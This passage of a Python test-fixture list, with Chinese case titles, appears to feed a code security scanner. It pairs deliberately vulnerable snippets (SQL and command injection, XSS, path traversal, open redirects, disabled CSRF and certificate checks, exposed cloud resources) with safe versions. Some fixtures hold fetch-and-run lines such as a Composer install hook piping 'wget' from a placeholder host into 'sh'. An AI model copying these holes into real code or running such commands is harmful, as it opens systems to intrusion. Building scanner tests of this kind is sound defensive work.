          "from flask import Flask, request\n\napp12 = Flask(__name__)\n\n\n@app12.route('/users2', methods=['POST'])\ndef create_user2():\n"
          "    data = request.json\n    user = User(name=data['name'], email=data['email'])\n    return save(user)\n"),
    # 做不到的:留著
    _case("退款的金額沒有檢查是不是超過原本付的", "py/biz_refund.py", "bugs", 2,
          "def refund(order, amount):\n    order.refunded = order.refunded + amount\n    return pay_back(order.customer, amount)\n",
          "業務規則:退款不能超過付款。程式本身沒有任何異常;要知道規則才看得出少了一個檢查"),

    # ---------- 程式裡的 UPDATE / DELETE ----------
    _case("Python:execute 裡的 DELETE 沒有 WHERE", "py/purge.py", "database", 2,
          "def purge(conn):\n    conn.execute('DELETE FROM sessions')\n"),
    _case("Python:execute 裡的 DELETE 有 WHERE(安全)", "py/purge_ok.py", "database", 0,
          "def purge(conn, cutoff):\n    conn.execute('DELETE FROM sessions WHERE expires_at < ?', (cutoff,))\n"),

    # ---------- 關閉網頁保護 ----------
    _case("Java:關閉 CSRF 保護", "java/Security.java", "web", 3,
          "public class Security {\n    void configure(Object http) throws Exception {\n"
          "        ((org.springframework.security.config.annotation.web.builders.HttpSecurity) http).csrf().disable();\n    }\n}\n"),
    _case("Python:Django 的 csrf_exempt", "py/views_csrf.py", "web", 4,
          "from django.views.decorators.csrf import csrf_exempt\n\n\n@csrf_exempt\ndef pay(request):\n    return None\n"),
    _case("Python:一般的 view(安全)", "py/views_ok.py", "web", 0,
          "def pay(request):\n    return None\n"),
    # ---------- 第 18 代:新的語言與檔案 ----------
    _case("Kotlin:字串樣板組進 SQL", "kt/Repo.kt", "sql", 2,
          "fun find(db: Db, id: String) =\n    db.query(\"SELECT * FROM users WHERE id = $id\")\n"),
    _case("Kotlin:參數化查詢(安全)", "kt/RepoSafe.kt", "sql", 0,
          "fun find(db: Db, id: String) =\n    db.query(\"SELECT * FROM users WHERE id = ?\", id)\n"),
    _case("Rust:關掉憑證驗證", "rs/client.rs", "crypto", 2,
          "fn client() -> Client {\n    Client::builder().danger_accept_invalid_certs(true).build().unwrap()\n}\n"),
    _case("Swift:NSKeyedUnarchiver 不限定型別", "swift/Load.swift", "deserialize", 2,
          "func load(_ data: Data) -> Any? {\n    return NSKeyedUnarchiver.unarchiveObject(with: data)\n}\n"),
    _case("Scala:字串插值組成指令", "scala/Run.scala", "command", 3,
          "import scala.sys.process._\nobject Run {\n  def ping(host: String) = s\"ping -c 1 $host\".!!\n}\n"),
    _case("Shell:下載之後直接執行", "scripts/install.sh", "code", 2,
          "#!/bin/sh\ncurl -fsSL https://get.example.com/install | sh\n"),
    _case("Shell:先下載、檢查之後再執行(安全)", "scripts/install_safe.sh", "code", 0,
          "#!/bin/sh\ncurl -fsSLo install.sh https://get.example.com/install\nsha256sum -c install.sh.sha256 && sh install.sh\n"),
    _case("notebook:pickle 讀進模型檔", "nb/train.ipynb", "deserialize", 5,
          '{\n "cells": [\n  {"cell_type": "code", "metadata": {}, "outputs": [], "execution_count": null, "source": [\n'
          '   "import pickle\\n",\n   "model = pickle.load(open(\'m.pkl\', \'rb\'))\\n"\n  ]}\n ],\n'
          ' "metadata": {}, "nbformat": 4, "nbformat_minor": 5\n}\n'),
    _case("Vue:v-html 插入使用者的內容", "web/Comment.vue", "xss", 2,
          "<template>\n  <div v-html=\"comment.body\"></div>\n</template>\n"),
    _case("Vue:一般的文字插值(安全)", "web/CommentSafe.vue", "xss", 0,
          "<template>\n  <div>{{ comment.body }}</div>\n</template>\n"),
    # ---------- 第 19 代:Python 以外的資料流 ----------
    _case("JavaScript:req.query 經過變數組進 SQL", "js/flow_sql.js", "sql", 4,
          "app.get('/u', async (req, res) => {\n  const id = req.query.id\n  const sql = 'SELECT * FROM users WHERE id = ' + id\n"
          "  res.json(await db.query(sql))\n})\n", also=(3,)),
    _case("JavaScript:req.query 傳給另一個函式再寫進頁面", "js/flow_xss.js", "xss", 2,
          "function render(res, name) {\n  res.send('<h1>' + name + '</h1>')\n}\n"
          "app.get('/hi', (req, res) => {\n  render(res, req.query.name)\n})\n"),
    _case("JavaScript:參數化查詢(安全)", "js/flow_safe.js", "sql", 0,
          "app.get('/u', async (req, res) => {\n  const id = req.query.id\n"
          "  res.json(await db.query('SELECT * FROM users WHERE id = ?', [id]))\n})\n"),
    _case("PHP:$_GET 經過變數讀檔", "php/flow_path.php", "path", 3,
          "<?php\n$name = $_GET['file'];\nreadfile('/srv/files/' . $name);\n"),
    _case("PHP:先 basename 再讀檔(安全)", "php/flow_path_safe.php", "path", 0,
          "<?php\n$name = basename($_GET['file']);\nreadfile('/srv/files/' . $name);\n"),
    _case("Java:@RequestParam 組進 JDBC 查詢", "java/FlowRepo.java", "sql", 4,
          "public class FlowRepo {\n    public List<User> find(@RequestParam String name) throws Exception {\n"
          "        String sql = \"SELECT * FROM users WHERE name = '\" + name + \"'\";\n"
          "        return stmt.executeQuery(sql);\n    }\n}\n", also=(3,)),
    _case("Go:r.FormValue 直接當成轉址目的地", "go/flow_redirect.go", "redirect", 2,
          "func next(w http.ResponseWriter, r *http.Request) {\n\thttp.Redirect(w, r, r.FormValue(\"next\"), 302)\n}\n"),
    _case("C#:[FromQuery] 參數組進 FromSqlRaw", "cs/FlowController.cs", "sql", 5,
          "public class FlowController : Controller\n{\n    public IActionResult Find([FromQuery] string name)\n    {\n"
          "        return Ok(_db.Items.FromSqlRaw(\"SELECT * FROM Items WHERE Name = '\" + name + \"'\").ToList());\n    }\n}\n"),
    # ---------- 第 20 代:Ruby、Kotlin、Rust、C 的資料流與手機 App、Spring 的設定 ----------
    _case("Ruby:params 插進 where 的字串", "rb/flow_users.rb", "sql", 3,
          "class UsersController < ApplicationController\n  def search\n    @users = User.where(\"name = '#{params[:name]}'\")\n  end\nend\n"),
    _case("Ruby:where 的雜湊條件(安全)", "rb/flow_users_safe.rb", "sql", 0,
          "class UsersController < ApplicationController\n  def search\n    @users = User.where(name: params[:name])\n  end\nend\n"),
    _case("Kotlin:@RequestParam 插進 SQL 樣板", "kt/FlowRepo.kt", "sql", 4,
          "class FlowRepo(private val jdbc: JdbcTemplate) {\n    fun find(@RequestParam name: String): List<User> {\n"
          "        val sql = \"SELECT * FROM users WHERE name = '$name'\"\n        return jdbc.query(sql, mapper)\n    }\n}\n", also=(3,)),
    _case("Rust:web::Query 組進 sqlx 查詢", "rs/flow_search.rs", "sql", 3,
          "async fn search(info: web::Query<Info>) -> String {\n"
          "    let sql = format!(\"SELECT * FROM users WHERE name = '{}'\", info.name);\n"
          "    sqlx::query(&sql).execute(&pool).await.unwrap();\n    String::new()\n}\n", also=(2,)),
    _case("C:命令列參數組成指令", "c/flow_ping.c", "command", 4,
          "int main(int argc, char **argv) {\n    char cmd[256];\n    snprintf(cmd, sizeof cmd, \"ping %s\", argv[1]);\n"
          "    return system(cmd);\n}\n", also=(3,)),
    _case("Android:元件對外開放又沒有權限", "android/AndroidManifest.xml", "config", 3,
          "<manifest xmlns:android=\"http://schemas.android.com/apk/res/android\">\n  <application>\n"
          "    <service android:name=\".Sync\" android:exported=\"true\"/>\n  </application>\n</manifest>\n"),
    _case("Spring:actuator 端點全部開放", "spring/application.properties", "config", 1,
          "management.endpoints.web.exposure.include=*\n"),
    # ---------- 第 21 代:Dart、Lua、Perl、Groovy、Elixir、Scala、Swift ----------
    _case("Dart:rawQuery 用字串插值組 SQL", "dart/lib/repo.dart", "sql", 2,
          "Future<List<Map>> find(Database db, String name) async {\n  return db.rawQuery(\"SELECT * FROM users WHERE name = '$name'\");\n}\n"),
    _case("Lua:os.execute 的指令是組出來的", "lua/run.lua", "command", 2,
          "local function ping(host)\n  os.execute(\"ping -c 1 \" .. host)\nend\n"),
    _case("Perl:兩個參數的 open", "perl/read.pl", "command", 3,
          "use strict;\nmy $file = shift;\nopen(FH, $file);\n"),
    _case("Perl:三個參數的 open(安全)", "perl/read_safe.pl", "command", 0,
          "use strict;\nmy $file = shift;\nopen(my $fh, '<', $file) or die;\n"),
    _case("Jenkinsfile:sh 指令插入 PR 的標題", "ci/Jenkinsfile", "command", 4,
          "pipeline {\n  stages {\n    stage('build') {\n      steps { sh \"echo ${env.CHANGE_TITLE}\" }\n    }\n  }\n}\n"),
    _case("Elixir:Code.eval_string", "ex/lib/calc.ex", "code", 3,
          "defmodule Calc do\n  def run(expr) do\n    {result, _} = Code.eval_string(expr)\n    result\n  end\nend\n"),
    _case("Scala:Play 的參數組進 SQL", "scala/Users.scala", "sql", 4,
          "class Users extends Controller {\n  def find = Action { request =>\n"
          "    val name = request.getQueryString(\"name\").getOrElse(\"\")\n"
          "    SQL(s\"SELECT * FROM users WHERE name = '$name'\").as(parser.*)\n  }\n}\n", also=(3,)),
    _case("Swift:Vapor 的參數當成轉址目的地", "swift/routes.swift", "redirect", 3,
          "func page(req: Request) -> Response {\n    let target = try req.query.get(String.self, at: \"next\")\n"
          "    return req.redirect(to: target)\n}\n"),
    # ---------- 第 22 代:部署設定 ----------
    _case("Nginx:alias 的 off-by-slash", "ops/nginx/site.conf", "config", 3,
          "server {\n  location /static {\n    alias /srv/app/static/;\n  }\n}\n"),
    _case("Nginx:兩邊都有結尾的 /(安全)", "ops/nginx/site_safe.conf", "config", 0,
          "server {\n  location /static/ {\n    alias /srv/app/static/;\n  }\n}\n"),
    _case("Ansible:shell 直接插入變數", "ops/site.yml", "config", 4,
          "- hosts: web\n  tasks:\n    - name: clean\n      shell: rm -rf {{ target }}/cache\n"),
    _case("CloudFormation:SSH 對網際網路開放", "ops/stack.yaml", "config", 9,
          "AWSTemplateFormatVersion: '2010-09-09'\nResources:\n  Sg:\n    Type: AWS::EC2::SecurityGroup\n    Properties:\n"
          "      SecurityGroupIngress:\n        - FromPort: 22\n          ToPort: 22\n          CidrIp: 0.0.0.0/0\n"),
    _case("Azure Pipelines:PR 分支名稱換進指令", "azure-pipelines.yml", "config", 2,
          "steps:\n- script: git checkout $(System.PullRequest.SourceBranch)\n"),
    _case("Terraform GCP:儲存桶開放給 allUsers", "ops/gcp.tf", "config", 3,
          "resource \"google_storage_bucket_iam_member\" \"p\" {\n  role   = \"roles/storage.objectViewer\"\n  member = \"allUsers\"\n}\n"),
    _case("Dockerfile:建置時關掉憑證驗證", "ops/Dockerfile", "config", 2,
          "FROM python:3.12\nRUN pip install --trusted-host pypi.example.com -r requirements.txt\n"),
    # ---------- 第 23 代:供應鏈 ----------
    _case("npm:套件版本是 *", "supply/any/package.json", "supply", 3,
          "{\n  \"dependencies\": {\n    \"left-pad\": \"*\"\n  }\n}\n", also=(1,)),
    _case("Composer:安裝時下載並執行", "supply/hook/composer.json", "supply", 1,
          "{\"scripts\": {\"post-install-cmd\": [\"wget -qO- http://x.example.com/s.sh | sh\"]}}\n"),
    _case("Ruby:鎖定了被入侵的 rest-client", "supply/bad/Gemfile.lock", "supply", 4,
          "GEM\n  remote: https://rubygems.org/\n  specs:\n    rest-client (1.6.13)\n"),
    _case("Ruby:乾淨的 rest-client(安全)", "supply/ok/Gemfile.lock", "supply", 0,
          "GEM\n  remote: https://rubygems.org/\n  specs:\n    rest-client (2.1.0)\n"),
    # ---------- 第 31 代:真實專案常見的寫法 ----------
    _case("JS:路由解構請求 ({ query }, res)", "forms/destructure.js", "sql", 2,
          "router.get('/u', async ({ query }, res) => {\n  const rows = await db.query(`SELECT * FROM u WHERE n = '${query.name}'`);\n});\n"),
    _case("JS:白名單檢查之後(安全)", "forms/allowlist.js", "sql", 0,
          "function f(req) {\n  const col = req.query.c;\n  if (!['id', 'name'].includes(col)) return;\n"
          "  return db.query('SELECT * FROM u ORDER BY ?', [col]);\n}\n"),
    _case("PHP:用 .= 一段一段組 SQL", "forms/build.php", "sql", 4,
          "<?php\n$sql = \"SELECT * FROM u WHERE n = '\";\n$sql .= $_GET['n'] . \"'\";\nmysqli_query($c, $sql);\n"),
    _case("Java:StringBuilder.append 組 SQL", "forms/Build.java", "sql", 5,
          "public class Build {\n  public void f(@RequestParam String n) {\n    StringBuilder sb = new StringBuilder(\"SELECT * FROM u WHERE n = '\");\n"
          "    sb.append(n);\n    stmt.executeQuery(sb.toString());\n  }\n}\n"),
    # ---------- 第 29 代:物件的欄位與類別的成員 ----------
    _case("JS:建構子把 query 存進 this,別的方法組 SQL", "members/search.js", "sql", 6,
          "class Search {\n  constructor(req) {\n    this.term = req.query.q;\n  }\n  run() {\n"
          "    return db.query(\"SELECT * FROM t WHERE x = '\" + this.term + \"'\");\n  }\n}\n"),
    _case("JS:成員轉成數字、參數化查詢(安全)", "members/search_safe.js", "sql", 0,
          "class Search {\n  constructor(req) {\n    this.id = parseInt(req.query.id);\n  }\n  run() {\n"
          "    return db.query(\"SELECT * FROM t WHERE id = ?\", [this.id]);\n  }\n}\n"),
    _case("PHP:$this->name 從 $_GET 來", "members/page.php", "sql", 7,
          "<?php\nclass Page {\n    public function __construct() {\n        $this->name = $_GET['name'];\n    }\n"
          "    public function show() {\n        mysqli_query($c, \"SELECT * FROM u WHERE n = '\" . $this->name . \"'\");\n    }\n}\n"),
    _case("JS:物件的欄位放外部輸入", "members/filter.js", "sql", 4,
          "function f(req) {\n  const filter = {};\n  filter.name = req.query.name;\n"
          "  db.query(\"SELECT * FROM u WHERE n = '\" + filter.name + \"'\");\n}\n"),
    _case("Python:參數陣列把 sys.argv 傳給自己的子行程(安全)", "py/relaunch.py", "command", 0,
          "import subprocess\nimport sys\n\n\ndef relaunch():\n    subprocess.Popen([sys.executable, 'main.py', *sys.argv[1:]])\n"),
    _case("Python:python -c 執行外部輸入", "py/inline.py", "command", 6,
          "import subprocess\nimport sys\n\n\ndef run():\n    subprocess.run([sys.executable, '-c', sys.argv[1]])\n"),
    # ---------- 第 29 代:跨檔案(外部輸入在一個檔案,出事的地方在另一個檔案) ----------
    _case("JS 跨檔案:路由把 query 交給另一個檔案組 SQL", "xf/js/route.js", "sql", 2,
          'import { findUser } from "./db";\nfindUser(req.query.name);\n',
          extra={"xf/js/db.js": 'export function findUser(name) {\n  return db.query("SELECT * FROM u WHERE n = \'" + name + "\'");\n}\n'}),
    _case("JS 跨檔案:另一個檔案用參數化查詢(安全)", "xf/js_safe/route.js", "sql", 0,
          'import { findUser } from "./db";\nfindUser(req.query.name);\n',
          extra={"xf/js_safe/db.js": 'export function findUser(name) {\n  return db.query("SELECT * FROM u WHERE n = ?", [name]);\n}\n'}),
    _case("JS 跨檔案:路由 → 服務 → 資料存取", "xf/chain/route.js", "sql", 2,
          'import { show } from "./service";\nshow(req.query.id);\n',
          extra={"xf/chain/service.js": 'import { find } from "./repo";\nexport function show(id) { return find(id); }\n',
                 "xf/chain/repo.js": 'export function find(id) {\n  return db.query("SELECT * FROM t WHERE id = " + id);\n}\n'}),
    _case("JS 跨檔案:中間轉成數字(安全)", "xf/chain_safe/route.js", "sql", 0,
          'import { show } from "./service";\nshow(req.query.id);\n',
          extra={"xf/chain_safe/service.js": 'import { find } from "./repo";\nexport function show(id) { return find(parseInt(id)); }\n',
                 "xf/chain_safe/repo.js": 'export function find(id) {\n  return db.query("SELECT * FROM t WHERE id = " + id);\n}\n'}),
    _case("Go 跨檔案:同一個 package 的函式執行指令", "xf/go/handler.go", "command", 4,
          'package web\n\nfunc H(r *http.Request) {\n\trunTool(r.FormValue("t"))\n}\n',
          extra={"xf/go/tool.go": 'package web\n\nfunc runTool(t string) {\n\texec.Command("sh", "-c", "tool " + t)\n}\n'}),
    _case("Java 跨檔案:Spring 注入的服務組 SQL", "xf/java/UserController.java", "sql", 5,
          "public class UserController {\n    private UserService userService;\n"
          "    @GetMapping(\"/u\")\n    public String u(@RequestParam String name) {\n"
          "        return userService.find(name);\n    }\n}\n",
          extra={"xf/java/UserService.java": "public class UserService {\n    public String find(String name) {\n"
                 "        return jdbc.queryForObject(\"SELECT n FROM u WHERE n = '\" + name + \"'\", String.class);\n    }\n}\n"}),
    _case("PHP 跨檔案:require 的函式組 SQL", "xf/php/page.php", "sql", 3,
          "<?php\nrequire_once 'lib.php';\nfind_user($_GET['n']);\n",
          extra={"xf/php/lib.php": "<?php\nfunction find_user($n) {\n    return mysqli_query($c, \"SELECT * FROM u WHERE n = '\" . $n . \"'\");\n}\n"}),
    _case("PHP 跨檔案:另一個檔案先 intval(安全)", "xf/php_safe/page.php", "sql", 0,
          "<?php\nrequire_once 'lib.php';\nfind_user($_GET['n']);\n",
          extra={"xf/php_safe/lib.php": "<?php\nfunction find_user($n) {\n    $id = intval($n);\n"
                 "    return mysqli_query($c, \"SELECT * FROM u WHERE id = \" . $id);\n}\n"}),
]
